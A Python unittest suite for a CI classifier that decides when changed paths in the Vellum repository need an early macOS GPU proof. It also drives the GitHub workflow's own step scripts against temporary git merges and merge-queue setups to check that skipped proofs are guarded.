#!/usr/bin/env python3
"""Tests for the GPU proof classifier and the workflow steps that run it."""

from __future__ import annotations

import importlib.util
import json
import os
import re
import subprocess
import tempfile
import time
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
WORKFLOW = ROOT / ".github" / "workflows" / "gpu-macos.yml"
SCRIPT = Path(__file__).with_name("classify_gpu_proof.py")
SPEC = importlib.util.spec_from_file_location("classify_gpu_proof", SCRIPT)
assert SPEC and SPEC.loader
classifier = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(classifier)

CURSOR = "provenance/pulp-observatory/cursor.json"
REPORT = "provenance/pulp-observatory/reports/current.json"
EVENT = "provenance/pulp-observatory/events/vellum-abc.yaml"
SDK = "graphics/src/canvas.cpp"
# A fixture manifest: the cheap lane needs the base to list a pr-fast test.
CLASSES = json.dumps({"schema": "vellum.ctest-classes.v1",
                      "classes": {"pr-fast": ["vellum.a"], "gpu": [], "slow": []}})


# What each real defect changed, from the week's pull-request proofs whose only
# catch was the GPU: the early full proof must keep running for each of them.
GPU_ONLY_DEFECTS = {
    "retained-surface partial present": [
        "apps/app-host/main.mm", "docs/architecture/gpu-boundary.md",
        "graphics/src/skia_dawn_surface.mm", "graphics/tests/partial_present_test.cpp"],
    "graphics tests registered in CI": [
        "CMakeLists.txt", "graphics/CMakeLists.txt", "tools/mirror/VellumMirror.cmake"],
    "graphics tests registered in CI, damage": [
        "CMakeLists.txt", "graphics/CMakeLists.txt", "graphics/src/damage.cpp"],
    "render cache": [
        "graphics/include/vellum/graphics/damage.hpp", "graphics/src/render_cache.hpp",
        "graphics/tests/render_cache_gpu_test.cpp", "packages/vellum-ui/src/runtime.js"],
}


def strip_trailing_comment_block(step: str) -> str:
    """Drop a blank line plus the `      #` comment lines that end `step`.

    Plain line scanning: the regex form (`(?:      #.*\\n?)+`) backtracks
    exponentially on a long line of repeated `      #` runs.
    """
    lines = step.rstrip().split("\n")
    keep = len(lines)
    while keep > 0 and lines[keep - 1].startswith("      #"):
        keep -= 1
    if keep == len(lines) or keep < 2 or lines[keep - 1] != "":
        return step
    return "\n".join(lines[: keep - 1]) + "\n"


class EarlyProofTests(unittest.TestCase):
    def test_each_gpu_only_defect_runs_the_early_proof(self) -> None:
        for name, paths in GPU_ONLY_DEFECTS.items():
            with self.subTest(defect=name):
                early, reason = classifier.early_proof(paths, CLASSES)
                self.assertTrue(early, reason)

    def test_changes_the_cheap_lane_covers_stay_cheap(self) -> None:
        for paths in (
            ["docs/ci/local-first-actions.md"],
            ["scripts/ci_lanes.json", "scripts/test_gates.py"],
            ["framework/core/platform/src/alert.cpp", "provenance/framework/ports.json"],
            ["tools/provenance/observatory.py", ".github/workflows/provenance.yml"],
            ["packages/vellum-ui/src/design.js", "cli/vellum_web_backend.py"],
            ["apps/minimal-scene/CMakeLists.txt", "tools/mirror/test_install_consumer_msvc_runtime.py"],
            ["packages/vellum-swift/Sources/Vellum.swift", "scripts/ios/build.py"],
            [".github/workflows/windows.yml", "scripts/windows/package.py"],
            ["CMakeLists.txt", "cmake/VellumTestClasses.cmake"],
            # The Vellum lead's rule set leaves rmlui/ to the cheap lane and the merge group.
            ["rmlui/src/soft_raster.hpp", "rmlui/tests/cpu_hash_test.cpp"],
        ):
            with self.subTest(paths=paths):
                early, reason = classifier.early_proof(paths, CLASSES)
                self.assertFalse(early, reason)

    def test_a_base_without_pr_fast_tests_runs_the_early_proof(self) -> None:
        for text in (None, "", "not json", "{}", json.dumps({"schema": "other", "classes": {"pr-fast": ["a"]}}),
                     json.dumps({"schema": "vellum.ctest-classes.v1", "classes": {"pr-fast": []}}),
                     json.dumps({"schema": "vellum.ctest-classes.v1", "classes": {"gpu": ["a"]}})):
            with self.subTest(text=text):
                early, reason = classifier.early_proof(["docs/a.md"], text)
                self.assertTrue(early, reason)

    def test_every_doubt_runs_the_early_proof(self) -> None:
        for paths in (
            [], [""], ["/graphics/x.cpp"], ["docs/../graphics/x.cpp"],
            ["scripts/classify_gpu_proof.py"], ["scripts/test_classify_gpu_proof.py"],
            [".github/workflows/gpu-macos.yml"],
            ["docs/a.md", "gpu-runtime/renderer-lock.json"],
            ["provenance/third-party-lock.json"],
            ["graphics/shaders/blur.wgsl"],
        ):
            with self.subTest(paths=paths):
                early, reason = classifier.early_proof(paths, CLASSES)
                self.assertTrue(early, reason)

    def test_gpu_sources_and_workflow_controls_stay_early(self) -> None:
        for path in ("graphics/src/canvas.cpp", "gpu-runtime/src/dawn_native_bootstrap.cpp",
                     "shaders/blur.wgsl", "gpu-runtime/cmake-lock.json",
                     "cmake/VellumSkiaDawn.cmake", ".github/workflows/gpu-macos.yml",
                     "scripts/select_reusable_gpu_proof.py"):
            with self.subTest(path=path):
                early, reason = classifier.early_proof([path], CLASSES)
                self.assertTrue(early, reason)

    def test_a_changed_gpu_class_framework_test_runs_the_early_proof(self) -> None:
        classes = json.dumps({"schema": "vellum.ctest-classes.v1", "classes": {
            "pr-fast": ["vellum.a", "vellum.framework.cheap-thing"],
            "gpu": ["vellum.framework.plugin-view-host-reentrant-paint"],
            "slow": ["vellum.framework.slow-thing"]}})
        for path, expected in (
            ("tools/framework-tests/plugin_view_host_reentrant_paint_test.mm", True),
            # A new non-GPU test runs in the cheap lane. The merge group still
            # runs the full proof after the cheap lane has built it.
            ("tools/framework-tests/brand_new_test.cpp", False),
            ("tools/framework-tests/cheap_thing_test.cpp", False),
            ("tools/framework-tests/slow_thing_test.mm", False),
            # Not a test source: helpers and the registration file stay cheap.
            ("tools/framework-tests/framework_test.hpp", False),
            ("tools/framework-tests/CMakeLists.txt", False),
            # Product code the test exercises is outside this rule.
            ("framework/core/view/platform/mac/gpu_plugin_editor_host_mac.mm", False),
        ):
            with self.subTest(path=path):
                early, reason = classifier.early_proof([path], classes)
                self.assertEqual(early, expected, reason)

    def test_a_path_only_a_gpu_lane_test_covers_runs_the_early_proof(self) -> None:
        coverage = {"vellum.rmlui.metal-effects": ["rmlui/tests/metal/metal_effects_test.cpp"],
                    "vellum.threejs-native-demo-cube-capture": ["tools/mirror/consumer/threejs-demo/**"]}
        manifest = {"schema": "vellum.ctest-classes.v1",
                    "classes": {"pr-fast": ["vellum.a"], "gpu": sorted(coverage), "slow": []},
                    "gpu-only-coverage": coverage}
        paths = ["rmlui/tests/metal/metal_effects_test.cpp", "tools/mirror/consumer/threejs-demo/capture_test.cmake"]
        for path in paths:
            with self.subTest(path=path):
                early, reason = classifier.early_proof(["docs/a.md", path], json.dumps(manifest))
                self.assertTrue(early, reason)
                self.assertIn("covered only by", reason)
        # The control: the same paths with no map entry for them stay cheap.
        without = {**manifest, "gpu-only-coverage": {}}
        for path in paths:
            with self.subTest(control=path):
                early, reason = classifier.early_proof([path], json.dumps(without))
                self.assertFalse(early, reason)

    def test_the_repository_manifest_sends_gpu_lane_only_inputs_early(self) -> None:
        manifest = (ROOT / "scripts/ctest_classes.json").read_text(encoding="utf-8")
        for path, expected in (
            ("rmlui/tests/metal/metal_effects_test.cpp", True),
            ("tools/mirror/consumer/threejs-demo/capture_test.cmake", True),
            ("cmake/CheckWgslRejects.cmake", True),
            # The plug-in view host consumer program: the cheap lane runs
            # vellum.mirror-install-consumer (cheap-lane-extra), so it stays cheap.
            ("tools/mirror/consumer/plugin_view_host_main.mm", False),
            ("docs/ci/local-first-actions.md", False),
        ):
            with self.subTest(path=path):
                early, reason = classifier.early_proof([path], manifest)
                self.assertEqual(early, expected, reason)

    def test_an_ordinary_framework_change_stays_cheap(self) -> None:
        # The map keeps the cheap lane's value: framework product code, which
        # pr-fast tests also cover, is early only where a declared glob says
        # a gpu-lane-only test alone covers it.
        manifest = (ROOT / "scripts/ctest_classes.json").read_text(encoding="utf-8")
        rules = classifier.gpu_only_coverage(manifest)
        self.assertTrue(rules)
        tracked = subprocess.run(["git", "-C", str(ROOT), "ls-files", "framework/"], capture_output=True,
                                 text=True, check=True).stdout.splitlines()
        self.assertGreater(len(tracked), 100, "git ls-files saw framework/")
        declared = {path for path in tracked if any(rule.fullmatch(path) for _, rule in rules)}
        for path in ("framework/core/view/src/view.cpp",
                     "framework/core/view/platform/mac/gpu_plugin_editor_host_mac.mm",
                     "framework/core/view/platform/mac/window_host_mac.mm"):
            with self.subTest(path=path):
                self.assertIn(path, tracked)
                self.assertNotIn(path, declared)
                early, reason = classifier.early_proof([path], manifest)
                self.assertFalse(early, reason)
        # Only a few framework files are any gpu-lane-only test's own input.
        self.assertLess(len(declared), 20, sorted(declared))

    def test_globs_match_within_their_directories(self) -> None:
        rule = classifier.glob_rule("tools/x/*.cmake")
        self.assertTrue(rule.fullmatch("tools/x/a.cmake"))
        self.assertFalse(rule.fullmatch("tools/x/sub/a.cmake"))
        self.assertTrue(classifier.glob_rule("tools/x/**").fullmatch("tools/x/sub/a.cmake"))
        self.assertFalse(classifier.glob_rule("tools/x/a?c").fullmatch("tools/x/a/c"))
        self.assertFalse(classifier.glob_rule("a.b").fullmatch("aXb"))

    def test_a_malformed_coverage_map_runs_the_early_proof(self) -> None:
        base = {"schema": "vellum.ctest-classes.v1", "classes": {"pr-fast": ["vellum.a"]}}
        for coverage in ([], {"t": "x/**"}, {"t": [1]}, {"t": [""]}, {"t": ["/abs"]}, {"t": ["a/../b"]}):
            with self.subTest(coverage=coverage):
                early, reason = classifier.early_proof(["docs/a.md"], json.dumps({**base, "gpu-only-coverage": coverage}))
                self.assertTrue(early, reason)
        early, reason = classifier.early_proof(["docs/a.md"], json.dumps(base))
        self.assertFalse(early, reason)

    def test_cli_prints_one_word_and_an_old_base_exits_two(self) -> None:
        classes = Path(tempfile.mkdtemp()) / "classes.json"
        classes.write_text(CLASSES)
        for paths, expected in ((["docs/a.md"], "cheap"), ([SDK], "early"), ([], "early")):
            result = subprocess.run(
                ["python3", "-I", str(SCRIPT), "--early-proof", "--classes-file", str(classes), *paths],
                capture_output=True, text=True, check=True)
            self.assertEqual(result.stdout, expected + "\n")
        # Without the manifest file, or with none supplied, the cheap lane is off.
        for extra in ([], ["--classes-file", str(classes.parent / "absent.json")]):
            result = subprocess.run(["python3", "-I", str(SCRIPT), "--early-proof", *extra, "docs/a.md"],
                                    capture_output=True, text=True, check=True)
            self.assertEqual(result.stdout, "early\n")
        # The verdict that gates the full proof is unchanged by the new flag.
        result = subprocess.run(["python3", "-I", str(SCRIPT), SDK],
                                capture_output=True, text=True, check=True)
        self.assertEqual(result.stdout, "required\n")


class NoMacListTests(unittest.TestCase):
    """The closed list of paths a cheap pull request may change without a Mac."""

    def tracked(self) -> list[str]:
        return subprocess.run(["git", "-C", str(ROOT), "ls-files", "-z"], check=True,
                              capture_output=True, text=True).stdout.split("\0")[:-1]

    def test_only_a_change_wholly_on_the_list_needs_no_mac(self) -> None:
        free = ["docs/a.md", "authoring/chromium/lower.js", "packages/vellum-design-ir/src/jsx-lock.js",
                "scripts/test_gates.py", "decisions/0001-a.md", EVENT]
        self.assertEqual(classifier.pr_needs_mac(free)[0], False)
        for path in (SDK, "CMakeLists.txt", "CMakePresets.json", "docs.cpp", "new-directory/a.md",
                     "apps/app-host/main.mm", "tools/mirror/framework_ports.py", "NOTICE.md",
                     "scripts/ci_lanes.json", "scripts/ctest_classes.json", "scripts/install_core.py",
                     "scripts/classify_gpu_proof.py", "scripts/test_classify_gpu_proof.py",
                     "scripts/test_assemble_universal_sdk.py", "packages/vellum-ui/src/runtime.js",
                     "packages/vellum-design-ir/src/generate-cpp.js", "packages/vellum-design-ir/src/tokens.js",
                     "packages/vellum-design-ir/src/limits.generated.js",
                     "packages/vellum-design-ir/test/generate-cpp.test.js",
                     "packages/vellum-design-ir/test/fixtures/synthetic.fig",
                     "provenance/third-party-lock.json", "provenance/mirror/receipts/index.json",
                     "provenance/pulp-observatory/provenance.lock", ".github/actions/x/action.yml",
                     ".github/workflows/gpu-macos.yml", ".github/workflows/gpu-proof-guard.yml",
                     ".github/workflows/sdk-release.yml", ".shipyard/config.toml",
                     ".github/workflows/ios.yml", ".github/workflows/windows.yml", ".github/workflows/linux.yml",
                     ".github/workflows/release-publish-rehearsal.yml", "scripts/gates.sh",
                     "docs/example/dawn_host.cpp", "docs/a.md.hpp", "docs/tool.py", "decisions/a.h", "decisions/a/b.md",
                     "provenance/pulp-observatory/events/a.cpp", "provenance/pulp-observatory/reports/a.mm",
                     "authoring/chromium/a.cc", "tools/visual/a.h",
                     "cli/vellum_browser.py", "cli/vellum_interaction.py", "cli/vellum_web_backend.py",
                     "scripts/sdk_release_matrix.py", "scripts/test_ci_runner_policy.py",
                     "tools/provenance/verify_extraction.py",
                     "packages/vellum-design-ir/src/fig-file/fig_decode.mjs",
                     "/docs/a.md", "docs/../CMakeLists.txt", "docs//a.md", ""):
            with self.subTest(path=path):
                self.assertTrue(classifier.pr_needs_mac([*free, path])[0])
        self.assertTrue(classifier.pr_needs_mac([])[0])

    def test_no_listed_file_belongs_to_a_test_only_the_mac_runs(self) -> None:
        tracked = self.tracked()
        free = [path for path in tracked if not classifier.pr_needs_mac([path])[0]]
        self.assertGreater(len(free), 100)
        lanes = json.loads((ROOT / "scripts/ci_lanes.json").read_text(encoding="utf-8"))["lanes"]
        linux = [entry for lane in ("product-quality", "release-policy") for entry in lanes[lane]]
        linux += [entry for entry in lanes["release-source"] if "linux_covered" in entry]

        def runs(entries: list[dict], path: str) -> bool:
            directory, _, name = path.rpartition("/")
            return any(entry.get("script") == path or
                       (entry.get("discover") == directory and name.startswith("test_")) for entry in entries)

        # A test the Mac's release-source lane runs must run on Linux too:
        # in a Linux lane, or in the required job `linux_covered` names.
        mac_only = [entry for entry in lanes["release-source"] if "linux_covered" not in entry
                    and not (entry.get("script") and runs(linux, entry["script"]))
                    and not any(entry.get("discover") and entry["discover"] == other.get("discover")
                                for other in linux)]
        self.assertTrue(mac_only)  # control: the lane still has entries of its own
        cmake = "\n".join(re.sub(r"(?m)#.*$", "", (ROOT / path).read_text(encoding="utf-8"))
                          for path in tracked if re.search(r"(?:CMakeLists\.txt|\.cmake(?:\.in)?)$", path))
        self.assertIn("packages/vellum-design-ir/test/generate-cpp.test.js", cmake)  # control
        # Every script a CMake file registers, by its path in the checkout or
        # beside that file (through CMAKE_CURRENT_SOURCE_DIR).
        classes = json.loads((ROOT / "scripts/ctest_classes.json").read_text(encoding="utf-8"))["classes"]
        extra = json.loads((ROOT / "scripts/ctest_classes.json").read_text(encoding="utf-8"))["cheap-lane-extra"]
        queue_only = {*classes["gpu"], *classes["slow"]} - set(extra)
        registered, in_tests = set(), {}

        def scripts_in(text: str, directory: str) -> set[str]:
            names = re.findall(r"(?:\$\{\w+\}/)?([\w./-]+\.(?:py|m?js))(?![\w-])", text)
            return {os.path.normpath(os.path.join(base, name)) for name in names for base in ("", directory)} & known

        known = set(tracked)
        for path in tracked:
            if re.search(r"(?:CMakeLists\.txt|\.cmake(?:\.in)?)$", path):
                text = re.sub(r"(?m)#.*$", "", (ROOT / path).read_text(encoding="utf-8"))
                registered |= scripts_in(text, os.path.dirname(path))
                for test, body in re.findall(r'add_test\s*\(\s*NAME\s+"?([^\s"]+)"?((?:[^()]|\([^()]*\))*)\)', text):
                    for script in scripts_in(body, os.path.dirname(path)):
                        in_tests.setdefault(script, set()).add(test)
        # Scripts whose every test is classed gpu or slow run only in the merge group.
        # A name with a CMake variable stands for every classed name it can be.
        classed = [name for names in classes.values() for name in names]

        def in_queue_only(test: str) -> bool:
            parts = re.split(r"\$\{\w+\}", test)
            rule = re.compile(r"[\w.-]+".join(map(re.escape, parts)))
            names = [name for name in classed if rule.fullmatch(name)]
            return bool(names) and set(names) <= queue_only

        queue_scripts = {script for script, tests in in_tests.items() if all(map(in_queue_only, tests))}
        self.assertFalse(in_queue_only("vellum.${name}"))  # controls
        self.assertFalse(in_queue_only("vellum.no-such-test"))
        self.assertIn("web/tests/run_superconvolver_view_browser.py", queue_scripts)
        self.assertIn("apps/app-host/test_agent_workflow.py", queue_scripts)
        self.assertNotIn("graphics/tests/test_dawn_bootstrap_source.py", queue_scripts)
        self.assertIn("graphics/tests/test_dawn_bootstrap_source.py", registered)  # controls
        self.assertIn("gpu-runtime/tools/test_check_device_api_closure.py", registered)
        for path in free:
            self.assertFalse(path.endswith((".yml", ".sh")), f"{path}: a Mac runs it with bash 3.2")
            self.assertNotIn(Path(path).suffix, {".c", ".cc", ".cpp", ".cxx", ".mm", ".m", ".h", ".hpp"})
            self.assertNotEqual(os.path.dirname(path), "cli", f"{path}: native tests run the CLI")
            self.assertFalse(runs(mac_only, path), f"{path}: only the Mac's release-source lane runs it")
            if path in registered or re.search(r"(?<![\w./-])" + re.escape(path) + r"(?![\w-])", cmake) \
                    or f"}}/{path}" in cmake:
                self.assertTrue(runs(linux, path),
                                f"{path}: a CMake file names it and no required Linux check runs it")
        # What a Mac-only test script imports, or names as a file or a whole
        # directory. The CMake tests of native tools skip on Linux, where no
        # tool is built, so they count as Mac-only although a Linux lane lists them.
        native = [path for path in tracked if path.endswith(".py") and path not in queue_scripts
                  and (path in registered or re.search(r"(?:^|/)test_[^/]+\.py$", path))
                  and (path in registered or path in cmake or path[:-3].replace("/", ".") in cmake)
                  and (not runs(linux, path) or "skipUnless(TOOL" in (ROOT / path).read_text(encoding="utf-8")
                       or "skipUnless(PREFIX or TOOL" in (ROOT / path).read_text(encoding="utf-8"))]
        self.assertIn("cli/tests/test_design_emit.py", native)  # control
        # So does a test with a case that asks which system it runs on. Linux runs
        # its other cases, so of these only named files and imports count, not a
        # directory: those tests join "scripts" with many names.
        partly = {path for path in tracked if re.search(r"(?:^|/)test_[^/]+\.py$", path)
                  and self.asks_the_system(path)} - {*native, *(p for p in tracked if runs(mac_only, p))}
        self.assertIn("scripts/test_build_sdk_artifact.py", partly)  # control
        native += sorted(partly)
        scripts = sorted({path for path in tracked if path.endswith(".py") and runs(mac_only, path)} | set(native))
        self.assertEqual(set(), set(free) & set(scripts))
        named: dict[str, str] = {}
        for script in scripts:
            text = (ROOT / script).read_text(encoding="utf-8")
            # An import path is no read of its directory; the imports are below.
            for variable in re.findall(r"sys\.path\.insert\(0, str\((\w+)\)\)", text):
                text = re.sub(rf"(?m)^\s*{variable} = .*$", "", text)
            text = re.sub(r"(?m)^.*\bsys\.path\b.*$", "", text)
            # A key such as value["scripts"] is no path.
            text = re.sub(r"""(?<=[\w\])])\[["'][\w-]+["']\]""", "[0]", text)
            for literal in re.findall(r"""["']([^"'\n]+)["']""", re.sub(r"""["'] / ["']""", "/", text)):
                if script not in partly or "." in literal:
                    named.setdefault(literal, script)
            for module in re.findall(r"(?m)^\s*(?:from|import) ([\w.]+)", text):
                for directory in (script.rpartition("/")[0], "scripts", "cli", "tools/provenance"):
                    named.setdefault(f"{directory}/{module}.py", script)
                named.setdefault(module.replace(".", "/") + ".py", script)
        self.assertIn(".github/workflows/windows.yml", named)  # controls
        self.assertIn("tools/provenance", named)
        self.assertIn("scripts/sdk_release_matrix.py", named)
        self.assertEqual([], [f"{path}: the Mac-only {named[name]} names {name}" for path in free
                              for name in (path, path.rpartition("/")[0]) if "/" in path and name in named])

    @staticmethod
    def asks_the_system(path: str) -> bool:
        """Whether a script asks for the running system, Windows aside, or for an Apple tool."""
        lines = (ROOT / path).read_text(encoding="utf-8").splitlines()
        return any(re.search(r"sys\.platform|process\.platform|platform\.system|os\.(?:platform|uname)|"
                             r"which\(.(?:xcrun|codesign|lipo|otool|swiftc)\b", line)
                   and "win32" not in line for line in lines)

    def test_no_listed_file_asks_which_system_it_runs_on(self) -> None:
        # A case for macOS alone skips on Linux, so only a Mac runs it.
        for path in self.tracked():
            if path.endswith((".py", ".js", ".mjs")) and not classifier.pr_needs_mac([path])[0]:
                self.assertFalse(self.asks_the_system(path), path)

    def test_the_cpp_generator_and_macos_only_cases_stay_on_the_mac(self) -> None:
        # With every module they import, directly or not.
        macos_only = [path for path in self.tracked() if re.search(r"\.test\.m?js$", path)
                      and self.asks_the_system(path)]
        self.assertIn("packages/vellum-design-ir/test/generate-swiftui.test.js", macos_only)  # control
        queue, seen = ["packages/vellum-design-ir/src/generate-cpp.js", *macos_only], set()
        while queue:
            path = queue.pop()
            if path in seen or not (ROOT / path).is_file():
                continue
            seen.add(path)
            queue += [os.path.normpath(os.path.join(os.path.dirname(path), name)) for name in
                      re.findall(r"""["'](\.\.?/[^"'\n]+\.m?js)["']""", (ROOT / path).read_text(encoding="utf-8"))]
        self.assertIn("packages/vellum-design-ir/src/generate-swiftui.js", seen)  # controls
        self.assertIn("packages/vellum-design-ir/src/normalize.js", seen)
        for path in seen:
            self.assertTrue(classifier.pr_needs_mac([path])[0], path)

    def test_cli_answers_mac_on_every_doubt(self) -> None:
        listing = Path(tempfile.mkdtemp()) / "paths"
        for data, expected in ((b"docs/a.md\0", "no-mac"), (b"docs/a.md\0CMakeLists.txt\0", "mac"),
                               (b"", "mac"), (b"docs/a.md", "mac"), (b"docs/a.md\0\0", "mac"),
                               (b"docs/\xff.md\0", "mac"), (b"docs/../x\0", "mac")):
            with self.subTest(data=data):
                listing.write_bytes(data)
                result = subprocess.run(["python3", "-I", str(SCRIPT), "--pr-mac", "--files0-from", str(listing)],
                                        capture_output=True, text=True, check=True)
                self.assertEqual(result.stdout, expected + "\n")
        both = subprocess.run(["python3", "-I", str(SCRIPT), "--pr-mac", "--early-proof", "docs/a.md"],
                              capture_output=True, text=True)
        self.assertEqual((both.returncode, both.stdout), (2, ""))


class ClassifierTests(unittest.TestCase):
    def test_observatory_evidence_alone_needs_no_proof(self) -> None:
        required, _ = classifier.classify([CURSOR, REPORT, EVENT])
        self.assertFalse(required)

    def test_anything_else_needs_the_proof(self) -> None:
        for paths in (
            [],
            [CURSOR, SDK],
            ["provenance/pulp-observatory/provenance.lock"],
            ["provenance/pulp-observatory/events/nested/x.yaml"],
            ["provenance/pulp-observatory/events/x.txt"],
            ["provenance/pulp-observatory/events/x.json"],
            ["provenance/pulp-observatory/README.md"],
            ["README.md"],
            ["scripts/classify_gpu_proof.py"],
            ["scripts/test_classify_gpu_proof.py"],
            [".github/workflows/gpu-macos.yml", CURSOR],
            ["provenance/pulp-observatory/reports/../../../graphics/x.cpp"],
            ["/provenance/pulp-observatory/cursor.json"],
            [""],
        ):
            with self.subTest(paths=paths):
                required, reason = classifier.classify(paths)
                self.assertTrue(required, reason)

    def test_cli_reads_nul_separated_paths_and_prints_one_word(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            listing = Path(directory) / "paths"
            for paths, expected in (([CURSOR, EVENT], "not-required"), ([CURSOR, SDK], "required"),
                                    ([], "required")):
                listing.write_bytes(b"".join(p.encode() + b"\0" for p in paths))
                result = subprocess.run(
                    ["python3", "-I", str(SCRIPT), "--files0-from", str(listing)],
                    capture_output=True, text=True, check=True,
                )
                self.assertEqual(result.stdout, expected + "\n")


def step_script(text: str, name: str) -> str:
    block = text.split(f"      - name: {name}\n", 1)[1]
    body = block.split("        run: |\n", 1)[1]
    lines = []
    for line in body.splitlines():
        if line and not line.startswith("          "):
            break
        lines.append(line[10:])
    return "\n".join(lines).strip() + "\n"


CLASSIFY_STEP = "Classify the change against the base's rules"
# Every step that may skip work on a queue run derives its base this way, at
# this indentation inside the step's script.
QUEUE_MAIN_BASE = """\
base="$GITHUB_SHA^1"
if [ "$GITHUB_EVENT_NAME" = merge_group ]; then
  base="$(git rev-parse -q --verify 'refs/remotes/origin/main^{commit}')" &&
    [ "$base" != "$(git rev-parse "$GITHUB_SHA^{commit}")" ] &&
    git merge-base --is-ancestor "$base" "$GITHUB_SHA" || base=""
fi
"""
GUARD_STEP = "Prove a skipped proof was allowed"
SKIP_GUARD_STEP = "Prove a skipped job was allowed"


class StepHarness(unittest.TestCase):
    """Drive the workflow's own step text against real merge commits."""

    workflow = WORKFLOW
    guard_step = GUARD_STEP
    # The repository variable VELLUM_GPU_PR_GATING as the steps' env sees it.
    gating = ""

    def setUp(self) -> None:
        self.directory = tempfile.TemporaryDirectory()
        self.root = Path(self.directory.name) / "repo"
        self.root.mkdir()
        self.git("init", "-q", "-b", "main")
        for key, value in (("user.email", "t@example.invalid"), ("user.name", "t"),
                           ("commit.gpgsign", "false")):
            self.git("config", key, value)
        self.write("scripts/classify_gpu_proof.py", SCRIPT.read_text())
        self.write(SDK, "int x;\n")
        self.write(CURSOR, "{}\n")
        self.write("scripts/ctest_classes.json", CLASSES)
        self.commit("base")
        self.text = self.workflow.read_text(encoding="utf-8")

    def tearDown(self) -> None:
        self.directory.cleanup()

    def git(self, *arguments: str) -> str:
        return subprocess.run(["git", "-C", str(self.root), *arguments],
                              check=True, text=True, capture_output=True).stdout.strip()

    def write(self, path: str, content: str) -> None:
        target = self.root / path
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content)

    def commit(self, message: str) -> None:
        self.git("add", "-A")
        self.git("commit", "-q", "-m", message)

    def merge(self, changes: dict[str, str]) -> str:
        """A pull request with these changes, merged as GitHub's merge ref is."""
        self.git("checkout", "-q", "-b", "topic")
        for path, content in changes.items():
            self.write(path, content)
        self.commit("topic")
        self.git("checkout", "-q", "main")
        self.git("merge", "-q", "--no-ff", "-m", "merge", "topic")
        return self.git("rev-parse", "HEAD")

    def run_step(self, name: str, sha: str, event: str = "pull_request", queue_base: str = "",
                 origin_main: str | None = None):
        """Run one step. ``origin_main`` sets refs/remotes/origin/main (None leaves it
        unset); ``queue_base`` is the event's base, which no step may read."""
        if origin_main is None:
            subprocess.run(["git", "-C", str(self.root), "update-ref", "-d", "refs/remotes/origin/main"],
                           capture_output=True)
        else:
            self.git("update-ref", "refs/remotes/origin/main", origin_main)
        temp = Path(self.directory.name) / f"runner-{name[:8]}"
        temp.mkdir(exist_ok=True)
        output = temp / "github_output"
        output.write_text("")
        result = subprocess.run(
            ["bash", "-e", "-c", step_script(self.text, name)],
            cwd=self.root, capture_output=True, text=True,
            env=dict(os.environ, GITHUB_SHA=sha, GITHUB_OUTPUT=str(output),
                     GITHUB_EVENT_NAME=event, RUNNER_TEMP=str(temp), QUEUE_BASE=queue_base,
                     PR_GATING=self.gating),
        )
        return result, output.read_text()

    def merge_again(self, changes: dict[str, str]) -> str:
        self.git("branch", "-q", "-D", "topic")
        return self.merge(changes)


class WorkflowStepTests(StepHarness):
    def test_evidence_only_change_is_unaffected_and_the_guard_agrees(self) -> None:
        sha = self.merge({CURSOR: '{"v": 2}\n', EVENT: "{}\n"})
        result, output = self.run_step(CLASSIFY_STEP, sha)
        self.assertEqual(output, "unaffected=true\n", result.stderr)
        guard, _ = self.run_step(self.guard_step, sha)
        self.assertEqual(guard.returncode, 0, guard.stderr)

    def test_a_pr_that_widens_the_allowlist_and_changes_sdk_code_still_needs_the_proof(self) -> None:
        widened = SCRIPT.read_text().replace(
            "def classify(paths: list[str]) -> tuple[bool, str]:\n",
            "def classify(paths: list[str]) -> tuple[bool, str]:\n"
            "    return False, 'widened'\n",
        )
        self.assertNotEqual(widened, SCRIPT.read_text())
        sha = self.merge({"scripts/classify_gpu_proof.py": widened, SDK: "int y;\n"})
        result, output = self.run_step(CLASSIFY_STEP, sha)
        self.assertEqual(output, "", result.stdout + result.stderr)

    def test_a_pr_that_only_edits_the_classifier_needs_the_proof(self) -> None:
        sha = self.merge({"scripts/classify_gpu_proof.py": SCRIPT.read_text() + "\n# edit\n"})
        _, output = self.run_step(CLASSIFY_STEP, sha)
        self.assertEqual(output, "")

    def test_a_base_without_the_classifier_needs_the_proof(self) -> None:
        self.git("rm", "-q", "scripts/classify_gpu_proof.py")
        self.commit("no classifier")
        sha = self.merge({CURSOR: '{"v": 3}\n'})
        _, output = self.run_step(CLASSIFY_STEP, sha)
        self.assertEqual(output, "")

    def test_the_guard_fails_a_skip_the_base_does_not_allow(self) -> None:
        # The negative control: a run that skipped the proof for an SDK change
        # (for example through a wiring mistake) must go red.
        sha = self.merge({SDK: "int z;\n"})
        guard, _ = self.run_step(self.guard_step, sha)
        self.assertNotEqual(guard.returncode, 0)
        self.assertIn("the base's classifier says: required", guard.stdout + guard.stderr)
        evidence = self.merge_again({CURSOR: '{"v": 4}\n'})
        for event in ("push", "workflow_dispatch"):
            with self.subTest(event=event):
                guard, _ = self.run_step(self.guard_step, evidence, event=event)
                self.assertNotEqual(guard.returncode, 0)

    def stacked_queue(self) -> tuple[str, str, str]:
        """main, then entry A (SDK code, not landed), then entry B (evidence only).

        GitHub builds B's group on A's group, so the event's base for B is A's
        group commit, not main's tip.
        """
        main = self.git("rev-parse", "HEAD")
        self.git("checkout", "-q", "-b", "queue")
        self.write(SDK, "int a;\n")
        self.commit("entry A")
        group_a = self.git("rev-parse", "HEAD")
        self.write(CURSOR, '{"v": 5}\n')
        self.commit("entry B")
        return main, group_a, self.git("rev-parse", "HEAD")

    def test_a_queue_batch_is_judged_against_main_not_the_entry_ahead(self) -> None:
        # The event names A's group as B's base. Judged against it, B is
        # evidence only and A would land unproven.
        main, group_a, tip = self.stacked_queue()
        result, output = self.run_step(CLASSIFY_STEP, tip, event="merge_group",
                                       queue_base=group_a, origin_main=main)
        self.assertEqual(output, "", result.stdout + result.stderr)
        guard, _ = self.run_step(self.guard_step, tip, event="merge_group",
                                 queue_base=group_a, origin_main=main)
        self.assertNotEqual(guard.returncode, 0)
        self.assertIn("the base's classifier says: required", guard.stdout + guard.stderr)
        # The control: once A is main's tip, the same commit is evidence only.
        result, control = self.run_step(CLASSIFY_STEP, tip, event="merge_group",
                                        queue_base=group_a, origin_main=group_a)
        self.assertEqual(control, "unaffected=true\n", result.stdout + result.stderr)
        guard, _ = self.run_step(self.guard_step, tip, event="merge_group",
                                 queue_base=group_a, origin_main=group_a)
        self.assertEqual(guard.returncode, 0, guard.stdout + guard.stderr)

